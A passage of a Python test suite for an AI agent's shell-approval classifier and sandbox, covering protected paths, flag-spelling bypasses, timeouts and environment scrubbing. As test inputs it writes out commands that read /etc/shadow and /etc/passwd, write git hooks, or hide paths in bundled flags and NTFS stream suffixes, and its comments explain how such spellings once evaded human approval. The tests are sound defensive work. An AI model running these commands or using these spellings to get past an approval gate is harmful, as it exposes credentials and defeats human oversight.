        assert _within(_tiered, "a" + chr(0) + "b") is False

    @pytest.mark.parametrize("command", MALFORMED)
    def test_the_classifier_answers_instead_of_raising(
            self, command, _tiered):
        profile = classify_command(command, _tiered)
        assert profile.tier in (INERT, HOST_READ, SANDBOXED,
                                SANDBOXED_NET, UNKNOWN)

    @pytest.mark.parametrize("command", MALFORMED)
    def test_and_so_does_the_approval_gate(self, command, _tiered):
        """The reachable failure, at the layer it was reachable from:
        before Q3 this raised out of `registry.approval_needed()`, which
        has no handler above it.

        The assertion is deliberately only that a bool comes back. WHICH
        bool is platform-dependent -- `\\\\;` escapes on Windows and is
        inside the workspace on POSIX -- and pinning it either way would
        re-make the mistake this class exists to record. `isinstance`
        rather than `in (True, False)`, which reads like an assertion
        while being vacuously true.
        """
        assert isinstance(_asks(command, docker=True), bool)

    def test_a_resolvable_token_is_unaffected(self, _tiered):
        """The except must not swallow the normal answer -- a bare
        `except` here would make every token read as escaping and turn the
        whole inert tier into a prompt."""
        assert _within(_tiered, "notes.txt") is True
        assert _within(_tiered, os.path.join("sub", "notes.txt")) is True
        assert _within(_tiered, os.path.join("..", "escape.txt")) is False
        assert classify_command("cat notes.txt", _tiered).tier == INERT


# ===========================================================================
# ---- Protected segments: a command naming `.venastine/` always asks -------
# ===========================================================================

class TestProtectedSegmentsAlwaysAsk:
    """security/protected_paths.PROTECTED_SEGMENTS, read from the shell
    side: a command whose tokens name `.venastine/` always requires
    approval under tiered mode, whatever the sandbox classifies it as.

    The file tools DENY such a path outright (test_file_ops.py); the
    shell ASKS, because a command is free text and the token check
    refuses to parse it (G2) -- what slips past a token check still
    lands in front of a human with the full command text. The
    auto-approved INERT tier executes argv with NO shell (EP5), so its
    tokens ARE its arguments and the check is sound exactly there.
    """

    def test_an_inert_read_of_venastine_is_asked_about(self, _tiered):
        assert _asks("ls .venastine") is True
        assert _asks("cat .venastine/settings.json") is True

    def test_a_nested_and_a_traversal_reference_are_caught(self, _tiered):
        assert _asks("cat deep/nested/.venastine/mcp.json") is True
        assert _asks("cat sub/../.venastine/settings.json") is True

    def test_a_flag_assigned_reference_is_caught(self, _tiered):
        # The text check reads components of the RAW token, so a value
        # glued to a flag is caught the way --file=/etc/x is (hole 1).
        assert _asks("grep --path=.venastine/settings.json x") is True

    def test_an_untouched_command_is_unaffected(self, _tiered):
        assert _asks("cat notes.txt") is False
        assert _asks("ls -la") is False

    @pytest.mark.parametrize("spelling", [
        ".VENASTINE", ".VeNaStInE", ".Venastine"])
    def test_a_case_spelled_reference_is_caught_too(self, _tiered, spelling):
        """Batch 146. The segment list is compared case-folded now, and
        this classifier has TWO branches that read it: the raw token, and
        the realpath of the token. Only the second was reached through
        `protected_segment`, so folding there left the raw branch
        case-sensitive -- and the raw branch is the one for a token that
        does not resolve to anything, which is where a spelling the
        filesystem would accept is hardest to see.

        An approval here rather than a deny, which is what makes widening
        it safe: this classifier only ever ADDS a prompt.

        THE THIRD CASE IS THE ONE THAT DISCRIMINATES, and the mutation
        pass is why it is here: the first two are answered by the resolved
        branch as well, because with no such directory on disk `realpath`
        returns the path unchanged and the segment is still in it. A
        traversal that CANCELS the segment resolves to a path carrying
        nothing to find, so only the raw-token branch can answer -- which
        is the branch the fold had to reach.
        """
        assert _asks("cat %s/settings.json" % spelling) is True
        assert _asks("grep --path=%s/mcp.json x" % spelling) is True
        assert _asks("cat %s/../notes.txt" % spelling) is True

    def test_only_the_raw_branch_can_answer_a_cancelled_traversal(self,
                                                                  _tiered):
        """The proof that the case above is the discriminating one, stated
        as an assertion rather than left in a docstring.

        If `realpath` ever stopped cancelling the traversal, the test above
        would quietly become a third copy of the first two and the raw
        branch would be uncovered again. So this reads the resolved branch's
        own answer for that token and requires it to be None.
        """
        from security.protected_paths import protected_segment

        for spelling in (".venastine", ".VENASTINE"):
            token = "%s/../notes.txt" % spelling
            resolved = os.path.realpath(
                os.path.join(config.WORKSPACE_DIR, token))
            assert protected_segment(resolved) is None, (
                f"the resolved branch finds a segment in {resolved!r}, so "
                f"the test above no longer isolates the raw-token branch")
            assert _asks("cat " + token) is True

    def test_the_folded_set_is_what_both_branches_read(self):
        """The relation, not a third spelling of the list. `shell.py`
        imports the folded set rather than computing its own, because one
        derived value computed twice in two modules is how the two
        comparisons came to differ in the first place.
        """
        from security import protected_paths
        from tools.builtin import shell as shell_module

        assert (shell_module.PROTECTED_SEGMENTS_FOLDED
                is protected_paths.PROTECTED_SEGMENTS_FOLDED)
        assert protected_paths.PROTECTED_SEGMENTS_FOLDED == {
            s.casefold() for s in protected_paths.PROTECTED_SEGMENTS}

    def test_the_routing_is_unchanged_it_still_classifies_inert(self, _tiered):
        """EP6: approval and execution are one decision written twice --
        but this control is approval-side ONLY. When approved, the
        command still runs contained, where the read-only bind of
        `.venastine/` (§28 G6) is the write backstop."""
        profile = classify_command("cat .venastine/settings.json", _tiered)
        assert profile.tier == INERT
        assert containment_for(profile, docker_available=True) == CONTAINED

    def test_the_fallback_opt_in_no_longer_covers_a_protected_write(
            self, monkeypatch, tmp_path):
        """A write is a non-inert tier; with Docker down and the insecure
        fallback opted into, it auto-approved before this check existed.
        One opt-in must not answer for the directory the ro-mount exists
        to keep commands out of."""
        set_posture(monkeypatch, shell_approval_mode="tiered",
                    allow_host_backend=True, allow_insecure_fallback=True, auto_approve_host_commands=True)
        monkeypatch.setattr(config, "WORKSPACE_DIR", str(tmp_path))
        from tools.builtin import shell
        monkeypatch.setattr(shell, "is_docker_available", lambda: False)
        assert _asks("touch .venastine/notes.txt", docker=False) is False
        assert "refused" in shell.run({"command": "touch .venastine/notes.txt"})["error"]
        # The control: the same opt-in still covers an ordinary write.
        assert _asks("touch notes.txt", docker=False) is False

    def test_mode_never_still_answers_outright(self, monkeypatch, tmp_path):
        """The documented bypass, pinned rather than hidden: mode "never"
        is an opt-out of ALL approval and already auto-approves a host
        read of /etc/shadow. G3: the mode is the gate."""
        set_posture(monkeypatch, shell_approval_mode="never")
        monkeypatch.setattr(config, "WORKSPACE_DIR", str(tmp_path))
        assert _asks("cat .venastine/settings.json") is False

    def test_the_notice_says_why_an_inert_command_is_prompting(self, _tiered):
        notice = _shell_approval_notice(
            {"command": "cat .venastine/settings.json"})
        assert ".venastine" in notice
        plain = _shell_approval_notice({"command": "cat notes.txt"})
        assert ".venastine" not in plain


class TestTheContainerArgvUsesTheOneTokeniser:
    """`_docker_argv` calls `_inert_argv`, and does not re-do it (batch 108).

    `_inert_argv`'s docstring is explicit that it is ONE copy because the
    tokenisation is load-bearing -- "two copies of the rule would be two
    tokenisers free to drift, and the gap between two of them is where
    #157 arrived, twice". The container branch was the second copy, a bare
    `shlex.split(command)`, and it had already drifted in two ways:
    `posix=True` unconditionally where `_inert_argv` reads
    `posix=(platform.system() != "Windows")`, and no fallback for the
    ValueError an unbalanced quote raises.

    WHAT WOULD MAKE THE FIRST TEST BELOW VACUOUS, and it is why the second
    one exists. The drift is NOT observable: measured over 398,184
    generated strings that `_SHELL_METACHARACTERS` admits, `.split()`,
    `shlex.split(posix=True)` and `shlex.split(posix=False)` agree every
    time -- because the only characters the two modes disagree about are
    the three the regex rejects. So a behavioural test cannot kill a
    mutation that puts `shlex.split` back, and pretending otherwise would
    be the "needle matches its own haystack" survivor shape. The second
    test pins the CALL instead, which is the thing that was wrong.
    """

    def _trailing(self, command):
        """What the container would actually exec, with the `docker run`
        preamble dropped."""
        argv = sandbox._docker_argv(
            command, "/ws", network=False, argv=True, runtime=sandbox.DOCKER,
            name="n")
        return argv[argv.index(config.SANDBOX_DOCKER_IMAGE) + 1:]

    def test_the_container_and_the_host_agree_on_every_inert_command(self):
        corpus = TestTheTwoTokenisersCannotDisagree()
        seen_inert = 0
        for command in corpus._commands(4000):
            if not _is_inert(command):
                continue
            seen_inert += 1
            assert self._trailing(command) == sandbox._inert_argv(command)
        assert seen_inert > 20, (
            "the corpus stopped producing INERT commands, so this "
            "measured nothing")

    def test_the_container_branch_calls_inert_argv(self, monkeypatch):
        """The identity pin, because the behaviour is identical either way.

        A sentinel rather than a source scan: if the branch is rewritten
        to tokenise for itself, this argv never appears and the test
        fails, which a `shlex.split` mutation cannot dodge.
        """
        monkeypatch.setattr(sandbox, "_inert_argv",
                            lambda command: ["SENTINEL", command])

        assert self._trailing("cat notes.txt") == ["SENTINEL",
                                                   "cat notes.txt"]

# ===========================================================================
# ---- TECHNICAL_DEBT 34 (batch 117): the flag table, made true -------------
# ===========================================================================

class TestTheInertTierDoesNotClaimWritesItCannotSee:
    """`classify_command` reports `writes=False` for an inert command on the
    strength of `_DANGEROUS_FLAGS`, and that table was not doing the job its
    own comment described.

    Measured before the change: `uniq in.txt out.txt`, `tree -o out.txt` and
    `date -s 2024-01-01` were all inert with `_escapes_workspace` False, and
    `diff` -- the one table key that WAS inert -- had an empty set, so the
    check was skipped for it and the table guarded nothing at all.
    """

    def test_a_writing_flag_on_an_inert_command_is_not_inert(self):
        """`tree -o FILE` and `date -s TIME` write. Both were inert."""
        assert _is_inert("tree -o out.txt") is False
        assert _is_inert("date -s 2024-01-01") is False

    def test_the_reading_forms_of_the_same_commands_still_are(self):
        """The guard is the FLAG, not the command -- otherwise this is a
        tier change dressed up as a bug fix."""
        assert _is_inert("tree notes") is True
        assert _is_inert("date") is True
        assert _is_inert("diff a.txt b.txt") is True

    def test_the_equals_spelling_of_a_dangerous_flag_is_caught(self):
        """`--output=x` is ONE token, equal to neither `-o` nor `--output`,
        so an exact-match check passed it. `sort` is not on the inert list,
        so it is added here the way `test_dangerous_flags_rejected` adds
        `find` -- the denylist logic is what is under test, not the list.
        """
        original = list(config.INERT_COMMANDS)
        config.INERT_COMMANDS.append("sort")
        try:
            assert _is_inert("sort notes.txt") is True
            assert _is_inert("sort -o out.txt notes.txt") is False
            assert _is_inert("sort --output out.txt notes.txt") is False
            # The two spellings that used to pass:
            assert _is_inert("sort --output=out.txt notes.txt") is False
            assert _is_inert("sort -o=out.txt notes.txt") is False
        finally:
            config.INERT_COMMANDS[:] = original

    def test_uniq_is_off_the_list_because_its_write_is_positional(self):
        """THE STRUCTURAL ONE. GNU `uniq IN OUT` writes to its second
        positional argument, so no entry in a table of FLAGS can catch it.
        Removed from `config.INERT_COMMANDS` instead of guarded, because
        teaching the classifier which positions are outputs is what
        `_escapes_workspace`'s G2 argument forbids.
        """
        assert "uniq" not in config.INERT_COMMANDS
        assert _is_inert("uniq in.txt out.txt") is False

    def test_a_write_outside_the_workspace_was_always_refused(self):
        """Why the above was claim-accuracy and not an escape: the path
        check reads every token after the first as a path, so the dangerous
        version of the positional write never got out regardless of what
        the tier called it."""
        assert _escapes_workspace("uniq in.txt /etc/passwd", "/workspace") is True
        assert _escapes_workspace("uniq in.txt out.txt", "/workspace") is False


# ===========================================================================
# ---- S02-03 (batch 142): a reported timeout has to have stopped the work --
# ===========================================================================

class TestTheTimedOutFallbackStopsTheWork:
    """H7, quoted in this module's own `SessionProcess` docstring: "an IO
    bound that reports a timeout must have stopped the work, and a kill
    that can hang stops nothing". The one-shot host fallback reported a
    timeout and stopped the shell only.

    Measured before the fix. POSIX: the call returned on time, 3.00s
    against a 3s bound, and `pgrep -a sleep` listed FOUR survivors --
    with the control in the same run showing `start_new_session=True`
    alone changes nothing, because nothing signalled the group. Windows:
    30.21s against a 5s bound, 76 lines of work completed, because
    `subprocess.run` drains pipes the orphan still holds.

    The comparison that made it a defect rather than a platform limit is
    the other three one-shot routes: `_run_docker` kills the container,
    `_run_wsl_process` relies on a measured fact, and `_run_ssh_process`
    SAYS in the result the model reads that the remote command may still
    be running. This route neither reclaimed the work nor disclosed that
    it had not -- and it is the one with no isolation, so what it left
    behind was running with the user's own authority."""

    @staticmethod
    def _run(monkeypatch, proc, system, taskkill=None):
        """Drive the route with the platform answered.

        `subprocess.run` is ALWAYS replaced, and that is not
        tidiness: the double's pid is 4242, so a Windows
        reclamation here would send a real `taskkill /T /F /PID
        4242` at whatever process on the machine running the
        suite happens to hold that pid."""
        monkeypatch.setattr(sandbox.platform, "system",
                            lambda: system)
        # The rlimits too, because answering the platform reaches
        # `_unix_resource_limits`, which then does `import resource` --
        # absent on Windows, where this file mostly runs. They are
        # S02-06's subject, not this class's, and the real POSIX
        # behaviour is what the suite under WSL exercises.
        monkeypatch.setattr(sandbox, "_unix_resource_limits",
                            lambda *a, **kw: None)
        monkeypatch.setattr(sandbox.subprocess, "Popen",
                            lambda *a, **kw: proc)
        calls = [] if taskkill is None else taskkill
        monkeypatch.setattr(sandbox.subprocess, "run",
                            lambda args, **kw: calls.append(
                                list(args)))
        return _run_subprocess_fallback(
            "sleep 999", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above

    def test_the_group_is_signalled_and_not_only_the_shell(
            self, monkeypatch):
        """The defect itself: TERM to the GROUP, which is what reaches a
        shell's children (SS15)."""
        sent = []
        monkeypatch.setattr(sandbox.os, "getpgid", lambda pid: pid,
                            raising=False)
        monkeypatch.setattr(sandbox.os, "killpg",
                            lambda pgid, sig: sent.append((pgid, sig)),
                            raising=False)
        proc = _FallbackProc(timeouts=1)
        result = self._run(monkeypatch, proc, "Linux")
        assert sent == [(4242, signal.SIGTERM)]
        assert result["return_code"] == -1

    def test_a_survivor_is_forced_and_then_disclosed(self, monkeypatch):
        """TERM, grace, KILL -- and when it outlives even that, the
        stderr says so rather than asserting a stop that did not
        happen. `_run_ssh_process`'s honesty is the precedent, and this
        route needs it more: it has no isolation."""
        sent = []
        monkeypatch.setattr(sandbox.os, "getpgid", lambda pid: pid,
                            raising=False)
        monkeypatch.setattr(sandbox.os, "killpg",
                            lambda pgid, sig: sent.append((pgid, sig)),
                            raising=False)
        proc = _FallbackProc(timeouts=1, survives_kill=True)
        result = self._run(monkeypatch, proc, "Linux")
        assert sent == [(4242, signal.SIGTERM), (4242, sandbox._SIGKILL)]
        assert "may still be running" in result["stderr"]

    def test_a_reclaimed_timeout_says_the_work_was_stopped(
            self, monkeypatch):
        """The control for the sentence above: when the reclamation DID
        work, the message must not hedge."""
        monkeypatch.setattr(sandbox.os, "getpgid", lambda pid: pid,
                            raising=False)
        monkeypatch.setattr(sandbox.os, "killpg", lambda pgid, sig: None,
                            raising=False)
        result = self._run(monkeypatch, _FallbackProc(timeouts=1), "Linux")
        assert "process group were killed" in result["stderr"]
        assert "may still be running" not in result["stderr"]

    def test_on_windows_the_tree_is_killed_by_pid(self, monkeypatch):
        """There are no process groups to signal here, so `taskkill /T`
        is the tree walk -- the same call the session path makes."""
        calls = []
        self._run(monkeypatch, _FallbackProc(timeouts=1), "Windows",
                  taskkill=calls)
        assert calls == [["taskkill", "/T", "/F", "/PID", "4242"]]

    def test_the_drain_is_bounded_so_an_orphan_cannot_hold_the_call(
            self, monkeypatch):
        """THE WINDOWS HALF. The second `communicate` is the hand-over of
        whatever was already written, and it waits for EOF -- which an
        orphan holding the write end never sends. Two timeouts here, so
        the drain fails too, and the call must still come back with the
        bound it promised."""
        proc = _FallbackProc(timeouts=2)
        result = self._run(monkeypatch, proc, "Windows")
        assert result["return_code"] == -1
        assert "timed out" in result["stderr"]
        # THE BOUND ITSELF. Two calls: the wall clock, then the
        # drain -- and the drain's has to be a number. `None`
        # there is the defect, because EOF never comes while an
        # orphan holds the write end.
        assert len(proc.timeouts_seen) == 2, proc.timeouts_seen
        assert proc.timeouts_seen[0] == config.SANDBOX_TIMEOUT_SECONDS
        assert proc.timeouts_seen[1] == sandbox._DRAIN_AFTER_KILL_S

    def test_the_child_leads_its_own_group_on_posix_only(self):
        """`start_new_session` is necessary for the killpg above and is
        NOT `_isolation_kwargs()`: a session is stopped from elsewhere
        through `kill()`, while a one-shot is waited on in the function
        itself, so taking it out of the console's group on WINDOWS would
        only stop Ctrl+C reaching it while `taskkill /T` already
        reclaims the tree."""
        for system, expected in (("Linux", True), ("Windows", False)):
            with patch("security.sandbox.platform.system",
                       return_value=system), \
                 patch("security.sandbox._unix_resource_limits",
                       return_value=None), \
                 patch("security.sandbox.subprocess.Popen") as popen:
                popen.return_value = _FallbackProc()
                _run_subprocess_fallback("ls", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
            kwargs = popen.call_args.kwargs
            assert kwargs.get("start_new_session", False) is expected
            assert "creationflags" not in kwargs

    def test_an_interrupt_reclaims_before_it_unwinds(self, monkeypatch):
        """The cost of the group change, paid rather than ignored: the
        child no longer shares the console's group, so a Ctrl+C the
        terminal delivered did not reach it. Without this the fix would
        trade a timeout orphan for an interrupt orphan."""
        sent = []
        monkeypatch.setattr(sandbox.os, "getpgid", lambda pid: pid,
                            raising=False)
        monkeypatch.setattr(sandbox.os, "killpg",
                            lambda pgid, sig: sent.append(sig),
                            raising=False)

        class _Interrupted(_FallbackProc):
            def communicate(self, timeout=None):
                raise KeyboardInterrupt

        with pytest.raises(KeyboardInterrupt):
            self._run(monkeypatch, _Interrupted(), "Linux")
        assert sent == [signal.SIGTERM]

    def test_the_child_is_given_no_console(self, monkeypatch):
        """`subprocess.run(capture_output=True)` left stdin INHERITED.
        SS70 measured the identical omission on the WSL one-shot -- a
        command there read a string written to the harness's own stdin,
        a second reader of the console beside the CLI's one (N1). Every
        other route already passed DEVNULL."""
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value = _FallbackProc()
            _run_subprocess_fallback("ls", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
        assert popen.call_args.kwargs["stdin"] == subprocess.DEVNULL

    def test_a_normal_run_still_reports_its_own_output_and_code(self):
        """The equivalence half: none of the above may change what a
        command that finishes reports."""
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value = _FallbackProc(out="hi\n", err="warn",
                                               rc=3)
            result = _run_subprocess_fallback("echo hi", "/tmp/ws", "bash")  # nosec B108 - fixture path string, as above
        assert result == {"stdout": "hi\n", "stderr": "warn",
                          "return_code": 3}


class TestTheDangerousFlagSpellingFamily:
    """S01-01 (batch 142): the residual of the defect above.

    Batch 117 made the table true for the spellings it ENUMERATED. The
    parsers accept a small language: GNU `date` and `tree` both use
    `getopt_long`, where a short option with a required argument takes
    it attached (`-sSTRING` is POSIX getopt behaviour) and an
    unambiguous long-option prefix resolves. So three spellings were
    guarded and the rest of the family auto-approved -- a profile of
    `tier=INERT, writes=False, measured=True`, and under `tiered` that
    is covered by `auto_approved`.

    Traced token by token in the report; reproduced here as the table,
    because the thing that was wrong was a list of points standing in
    for a shape."""

    @pytest.mark.parametrize("command", [
        "date -s 2024-01-01",      # exact, guarded since 117
        "date --set=2024-01-01",   # `=` head, guarded since 117
        "date -s2024-01-01",       # attached short argument
        "date --s 2024-01-01",     # long option abbreviated
        "date --se=2024-01-01",    # both at once
        "tree -o out.txt",         # exact, guarded since 117
        "tree -oout.txt",          # attached short argument
        "tree -ao out.txt",        # a bundle of short options
        "tree -ao../escape.txt",   # bundled short option + attached non-letter arg
        "tree -ao.git/hooks/pre-commit",  # bundled short option + attached dot path
        "date -us2024-01-01",      # bundled short option + attached numeric arg
        "sort -ro/tmp/out.txt",    # bundled short option + attached slash path
    ])
    def test_every_spelling_the_parser_accepts_is_not_inert(
            self, command):
        assert _is_inert(command) is False

    @pytest.mark.parametrize("command", [
        "date", "date -u", "tree", "tree notes", "tree -L 2",
    ])
    def test_the_reading_forms_are_still_inert(self, command):
        """THE CONTROL, and the reason the rule is not "any flag on a
        tabled tool": these are the ordinary uses, and a guard that
        prompts for them is a tier change dressed up as a fix."""
        assert _is_inert(command) is True

    def test_a_bare_end_of_options_marker_is_not_a_flag(self):
        """`--` is a prefix of every long option, so a prefix rule that
        forgot it would refuse every command carrying one."""
        assert _is_inert("date --") is True

    def test_the_long_prefix_rule_errs_toward_asking(self):
        """`--s` resolves to `--set` for `date` and this does not try to
        decide whether a prefix is unambiguous -- that needs the tool's
        whole option list, which is the parsing G2 keeps out of the
        classifier. A false positive costs a PROMPT; a false negative
        costs the prompt the tier requires."""
        dangerous = frozenset({"-s", "--set"})
        assert sandbox._names_dangerous_flag("--se", dangerous) is True
        assert sandbox._names_dangerous_flag("--set", dangerous) is True
        # NOT the other direction: `--setting` is not an
        # abbreviation of `--set`, and getopt rejects it rather than
        # resolving it. Erring toward asking is not erring in every
        # direction -- a rule that matched this would refuse any
        # long flag beginning with a dangerous one's letters.
        assert sandbox._names_dangerous_flag("--setting", dangerous) is False
        assert sandbox._names_dangerous_flag("--x", dangerous) is False

    def test_a_value_carrying_a_dangerous_letter_is_read_as_a_value(self):
        """Rule 3's limit, written down: a token with a non-letter in it
        is a flag plus its argument, so only the FIRST letter is read as
        a flag. `tree -P*.txt` is not a write.

        Its sibling `tree -Pfoo` IS refused, because a purely alphabetic
        token is a bundle as far as this can tell. That asymmetry is the
        accepted cost and it costs a prompt."""
        dangerous = frozenset({"-o"})
        assert sandbox._names_dangerous_flag("-P*.txt", dangerous) is False
        assert sandbox._names_dangerous_flag("-Pfoo", dangerous) is True

    def test_the_table_is_still_consulted_by_command(self):
        """The flags are per-tool. `tree`'s `-o` must not make `cat -o`
        non-inert, or the table has become a global denylist."""
        assert _is_inert("cat -oout.txt") is True

    def test_an_attached_path_does_not_hide_from_the_escape_check(self):
        """THE HALF THE REPORT GOT WRONG, and this test is how it was
        found. S01-01 argues severity S3 rather than S2 on the grounds
        that "`_escapes_workspace` reads every token as a path
        regardless of this table, so an out-of-workspace write still
        lands at HOST_READ and always asks". Measured in batch 142:

            tree -o /etc/passwd        escapes=True
            tree -o/etc/passwd         escapes=False
            tree --output=/etc/passwd  escapes=True

        True for the spelling the report traced and false for the
        attached one, because a token that does not start with `/`
        reads as RELATIVE and lands under the root. So for that
        spelling neither half saw it.

        It is not only about writes: `grep -f FILE` and `file -f FILE`
        are inert commands whose short option takes a file, so this
        was an auto-approved READ of a host file -- and `file -f`
        echoes every unopenable line, which is the content."""
        for command in ("tree -o/etc/passwd", "grep -f/etc/passwd x",
                        "file -f/etc/shadow", "cat -A/etc/passwd",
                        "file -bf/etc/passwd", "grep -if/etc/passwd a.txt",
                        "tree -ao../escape.txt", "cat -../escape.txt"):
            assert _escapes_workspace(command, "/workspace") is True, \
                command

    def test_bundled_short_options_cannot_hide_protected_or_hook_paths(
            self, _tiered):
        """M-04: attached short-option bundles like `-if.venastine/mcp.json`
        or `-ao.git/hooks/pre-commit` must trigger the protected-segment and
        hook approval gates, not auto-approve."""
        from tools.builtin.shell import (
            _command_touches_hook,
            _command_touches_protected,
        )

        for command in (
            "grep -f.venastine/mcp.json a.txt",
            "grep -if.venastine/mcp.json a.txt",
            "file -bf.venastine/settings.json",
            "tree -ao.git/hooks/pre-commit",
        ):
            assert _command_touches_protected(command) is not None, command
            assert _asks(command) is True, command

        for command in (
            "grep -if.husky/pre-commit a.txt",
            "tree -ao.pre-commit-config.yaml",
            "file -bflefthook.yml",
        ):
            assert _command_touches_hook(command) is not None, command
            assert _asks(command) is True, command

        # M-05: trailing dots, spaces, and NTFS ADS suffixes in shell tokens
        for command in (
            "cat .venastine./mcp.json",
            "cat .venastine::$DATA/mcp.json",
            "cat .git./config",
            "cat .husky./pre-commit",
            "cat lefthook.yml::$DATA",
        ):
            assert _asks(command) is True, command

    def test_a_flag_that_carries_no_path_still_passes(self):
        """The control, and the reason the clause is sound: the tail of
        `-la` is `a` and the tail of `-n5` is `5`. Both are relative
        and land inside the workspace -- which is how this function has
        always passed flags, without recognising one. A rule that
        refused them would prompt for `ls -la`."""
        for command in ("ls -la", "head -n5 notes.txt", "date --",
                        "grep -i pattern notes.txt"):
            assert _escapes_workspace(command, "/workspace") is False, \
                command


class TestTheNetworkListIsNotSpelledTwice:
    """`NETWORK_ALLOWED_COMMANDS` is fourteen lowercase bare names, and
    Windows spells several of them with `.exe`.

    `curl.exe` matched nothing, which failed CLOSED -- it ran with
    `--network none` -- but not harmlessly: `not profile.network` is a
    condition for skipping approval in this module, so the same program was
    both denied the egress it needed and eligible for a shortcut the bare
    spelling is not.
    """

    def test_an_exe_suffix_still_names_the_same_program(self):
        assert _needs_network("curl.exe https://example.com", False) is True
        assert _needs_network("wget.exe https://example.com", False) is True

    def test_case_does_not_decide_it_either(self):
        assert _needs_network("CURL https://example.com", False) is True
        assert _needs_network("Curl.EXE https://example.com", False) is True

    def test_a_path_qualified_spelling_still_matches(self):
        """The behaviour that already worked, kept under test because the
        normalisation now happens in one helper rather than inline."""
        assert _needs_network("/usr/bin/pip install x", False) is True

    def test_the_carve_out_is_unchanged(self):
        """An inert command's arguments still never grant network, which is
        the one thing the normalisation must not widen."""
        assert _needs_network("grep curl notes.txt", True) is False
        assert _needs_network("cat curl.exe", True) is False


# ===========================================================================
# ---- allow_unisolated_host_commands ------------------------------------
# ===========================================================================


class TestUnisolatedSandboxFallback:
    """`allow_unisolated_host_commands` disables env scrubbing and Unix
    rlimits on ROUTE_FALLBACK ONLY, and ONLY when
    `host_fallback` is also enabled."""

    def test_unisolated_alone_never_enables_fallback_routing_or_containment(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        set_posture(monkeypatch, allow_insecure_fallback=False,
                    host_inherit_environment=True, host_no_limits=True)
        profile = classify_command("python x.py", ws)
        assert containment_for(profile, docker_available=False) == UNAVAILABLE
        assert sandbox._route(profile, False) == sandbox.ROUTE_UNAVAILABLE
        with pytest.raises(SandboxUnavailable, match="No container runtime"):
            run_sandboxed("python x.py", ws, docker_available=False)

    def test_unisolated_alone_keeps_fallback_helper_scrubbed_and_rlimited(
            self, tmp_path, monkeypatch):
        monkeypatch.setattr(sandbox.platform, "system", lambda: "Linux")
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setenv("CUSTOM_USER_VAR", "user-value")
        set_posture(monkeypatch, allow_insecure_fallback=False,
                    host_inherit_environment=True, host_no_limits=True)
        def fake_limit():
            return None
        with patch("security.sandbox._unix_resource_limits",
                   return_value=fake_limit) as limits, \
             patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value = _FallbackProc()
            _run_subprocess_fallback("echo hi", ws, "bash")
        limits.assert_called_once_with()
        kwargs = popen.call_args.kwargs
        assert kwargs["preexec_fn"] is fake_limit
        assert kwargs["env"] == _scrubbed_env()
        assert "CUSTOM_USER_VAR" not in kwargs["env"]

    def test_unisolated_fallback_inherits_host_env_and_skips_rlimits(
            self, tmp_path, monkeypatch):
        ws = str(tmp_path / "ws")
        os.makedirs(ws)
        monkeypatch.setenv("CUSTOM_TOOLCHAIN", "/opt/mytool/bin")
        monkeypatch.setenv("PATH", "/opt/mytool/bin:/usr/local/bin:/usr/bin")
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True,
                    host_inherit_environment=True, host_no_limits=True)
        with patch("security.sandbox.platform.system", return_value="Linux"), \
             patch("security.sandbox._unix_resource_limits") as limits, \
             patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value = _FallbackProc()
            result = run_sandboxed("python x.py", ws, docker_available=False)
        assert result["ran_on"] == "host"
        limits.assert_not_called()
        kwargs = popen.call_args.kwargs
        assert kwargs["preexec_fn"] is None
        assert kwargs["env"]["CUSTOM_TOOLCHAIN"] == "/opt/mytool/bin"
        assert kwargs["env"]["PATH"] == "/opt/mytool/bin:/usr/local/bin:/usr/bin"
        assert kwargs["stdin"] is subprocess.DEVNULL
        assert kwargs["start_new_session"] is True

    @pytest.mark.parametrize("system", ["Linux", "Windows"])
    def test_unisolated_fallback_strips_harness_vars_case_insensitively(
            self, monkeypatch, system):
        fake_env = {
            "PATH": "/opt/custom/bin:/usr/bin",
            "VIRTUAL_ENV": "/home/u/.venv",
            "VENASTINE_HOSTED": "shared",
            "venastine_redact_off": "1",
            "VENASTINE_MODELSCOPE_CLIENT_SECRET": "topsecret",
            "AGENT_PROVIDERS_FILE": "/etc/providers.json",
            "agent_secrets_file": "/etc/secrets.json",
            "VEN_ASKPASS_TOKEN": "tok-abc",
            "ven_askpass_port": "5555",
            "APP_DB_PATH": "/var/app.db",
            "app_db_path": "/var/app2.db",
        }
        monkeypatch.setattr(sandbox.platform, "system", lambda: system)
        monkeypatch.setattr(sandbox.os, "environ", fake_env)
        env = sandbox._unisolated_fallback_env()
        assert env["PATH"] == "/opt/custom/bin:/usr/bin"
        assert env["VIRTUAL_ENV"] == "/home/u/.venv"
        for key in env:
            upper = key.upper()
            assert not upper.startswith(("VENASTINE_", "AGENT_", "VEN_ASKPASS_")), key
            assert upper != "APP_DB_PATH"

    def test_unisolated_fallback_preserves_windows_cwd_guard_without_duplicates(
            self, monkeypatch):
        fake_env = {
            "PATH": r"C:\Python313;C:\Windows\System32",
            "NODEFAULTCURRENTDIRECTORYINEXEPATH": "",
            "nodefaultcurrentdirectoryinexepath": "0",
            "CUSTOM_VAR": "kept",
        }
        monkeypatch.setattr(sandbox.platform, "system", lambda: "Windows")
        monkeypatch.setattr(sandbox.os, "environ", fake_env)
        env = sandbox._unisolated_fallback_env()
        matches = [(k, v) for k, v in env.items()
                   if k.lower() == "nodefaultcurrentdirectoryinexepath"]
        assert matches == [("NoDefaultCurrentDirectoryInExePath", "1")]
        assert env["CUSTOM_VAR"] == "kept"

    def test_fallback_tolerates_a_variable_removed_during_enumeration(
            self, monkeypatch):
        # os.environ.copy() reads keys first and values later. Simulate
        # another thread unsetting a variable between those two steps.
        from collections import UserDict

        class ChangingEnvironment(UserDict):
            def __iter__(self):
                keys = tuple(self.data)
                self.data.pop("GONE", None)
                return iter(keys)

            def copy(self):
                return dict(self)

        source = ChangingEnvironment(
            GONE="gone", EMPTY="", PRESENT="keep", AGENT_INTERNAL="private")
        monkeypatch.setattr(sandbox.os, "environ", source)
        result = sandbox._unisolated_fallback_env()
        assert "GONE" not in source.data
        assert "GONE" not in result
        assert "AGENT_INTERNAL" not in result
